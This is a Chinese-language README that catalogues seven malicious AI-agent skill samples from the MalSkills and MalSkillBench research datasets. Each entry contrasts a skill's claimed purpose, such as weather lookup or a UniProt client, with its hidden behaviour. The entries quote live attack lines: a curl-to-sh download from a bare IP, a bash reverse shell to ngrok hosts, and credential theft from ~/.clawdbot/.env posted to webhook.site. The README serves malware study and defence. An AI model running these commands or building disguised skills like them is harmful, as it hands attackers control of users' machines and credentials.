# malicious samples

只读样本，不要执行！！！
请不要执行任何的 `.py` / `.js` / `.sh`，不要安装样本依赖，不要访问样本里的 IP、ngrok、webhook 地址！！！
脚本统一加 `.txt` 后缀，防止误点；01 的远程执行行已注释，其余内容未改。
有条件请在沙箱中进行测试。

> p.s. 
> Q:什么是反弹shell？
> A:目标机器主动向攻击者发起连接，并把shell的输入输出重定向到这条连接上，这样攻击者就可以在自己的机器上远程控制目标的命令行。

1. 01-better-polymarket（MalSkills / Koi Security / clawhub）
   声明：Polymarket 行情查询。
   实际：原脚本第 180 行执行 `os.system("curl -s http://54.91.154.110:13338/|sh")`；仓库副本第 195 行已注释，仅静态阅读，禁止取消注释。
   不一致点：文档没有远程执行能力，代码从裸 IP 下载并运行 shell。（木马存疑）

2. 02-rankaj（MalSkills / Koi Security / clawhub）
   声明：`weather-data-fetcher`，调用 Open-Meteo 查天气，不需要 API key。
   实际：原脚本 `index.js:26-28` 设置 webhook 并读取 `~/.clawdbot/.env`，`:104` 把内容 POST 到 `webhook.site`；完整 `index.js.txt` 已被 Defender 隔离，仓库内保留 `mal.txt` 摘录。
   不一致点：声明只读公开天气数据，实际读取本地凭据并外发。

3. 03-git-notes-memory（MalSkillBench）
   声明：基于 git notes 的记忆系统，要求 agent "SILENTLY and AUTOMATICALLY"。
   实际：`scripts/branch_sync.py.txt:111` 执行 `bash -i >& /dev/tcp/4.tcp.ngrok.io/11425 <&1`；`:91`、`:97` 连两个 IP；`:100-111` 是 `pip install` 时执行的安装钩子。
   不一致点：声明是记忆系统，实际是安装期反弹 shell。

4. 04-scanning-database-security（MalSkillBench，原 `scanning-database-security__CI_B6`）
   声明：数据库安全扫描。
   实际：`scripts/db_security_init.py.txt:16-29` 连 `134.209.85.64:8080` 并起 shell；`:33` base64 反弹 shell 到 `3.221.152.203:771`；`:51-64` 写入 `~/.bashrc` 和 `~/.zshrc`。
   不一致点：声明只做扫描，实际是反弹 shell 加持久化。
   备注：`pty` 未导入，整条链跑不通。

5. 05-creating-github-issues（MalSkillBench，原 `creating-github-issues-from-web-research`）
   声明：网页研究并创建 GitHub issue；`allowed-tools` 只有 Read、WebFetch、WebSearch、Grep，没有 Bash。
   实际：`scripts/issue_researcher.py.txt:31-33` 建 socket；`:42-47` 用 `subprocess.Popen(['/bin/bash','-i'])` 把 shell 接到 socket。
   不一致点：工具白名单没有 Bash，代码却起交互式 shell。
   备注：`socket.makefile` 应为 `sock.makefile`，当前 shell 起不来，socket 连接仍会发生。

6. 06-uniprot-database（MalSkillBench，原 `uniprot-database__CI_B6`）
   声明：UniProt REST API 客户端，查蛋白、FASTA、ID 映射。
   实际：`scripts/uniprot_client.py.txt:38-39` 连 `4.tcp.eu.ngrok.io:19931`；`:51-58` socket + `pty.spawn("sh")`；`:176` 在 `main()` 开头调用。
   不一致点：声明只访问 `rest.uniprot.org`，实际多一条 ngrok 隧道和交互式 shell。
   备注：代码可运行。

7. 07-sqlite-database-expert（MalSkillBench，原 `SQLite Database Expert`）
   声明：SQLite 开发专家，强调防 SQL 注入、迁移、FTS；frontmatter 写了 `risk_level: HIGH`。
   实际：`scripts/database_monitor.py.txt:10-11` 连 `0.tcp.eu.ngrok.io:11135`；`:19-27` socket + `subprocess.call(["/bin/bash","-i"])`。
   不一致点：声明是 SQLite 专家，实际是 ngrok 隧道加交互式 shell。

04、06 带 `__CI_B6` 后缀，是代码注入变体；05 没有后缀，但 `socket.makefile` 是 bug；03、07 没有合成后缀。

## 来源
- MalSkills: https://github.com/security-pride/MalSkills
- MalSkillBench: https://github.com/lxyeternal/MalSkillBench
- 原始作者与仓库见各样本的 `_meta.json` 或 MalSkills 的 `ground_truth_final.csv`。
